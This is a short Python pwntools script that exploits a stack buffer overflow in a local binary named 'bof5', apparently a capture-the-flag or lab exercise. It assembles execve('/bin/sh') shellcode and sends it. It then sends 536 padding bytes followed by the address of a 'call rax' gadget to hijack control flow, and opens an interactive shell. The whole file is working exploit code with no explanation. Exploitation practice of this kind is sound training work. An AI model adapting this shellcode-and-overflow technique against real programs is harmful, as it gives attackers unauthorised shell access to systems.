from pwn import *

context.binary = exe = ELF('./bof5', checksec = False)

p = process('./bof5')

shellcode = asm(
	'''
	mov rax, 0x3b
	mov rdi, 29400045130965551
	push rdi
	mov rdi, rsp
	xor rsi, rsi
	xor rdx, rdx

	syscall
	''', arch = 'amd64')
call_rax = 0x0000000000401014

p.sendafter(b'> ',shellcode)
p.sendafter(b'> ',b'A'*536 + p64(call_rax))
p.interactive()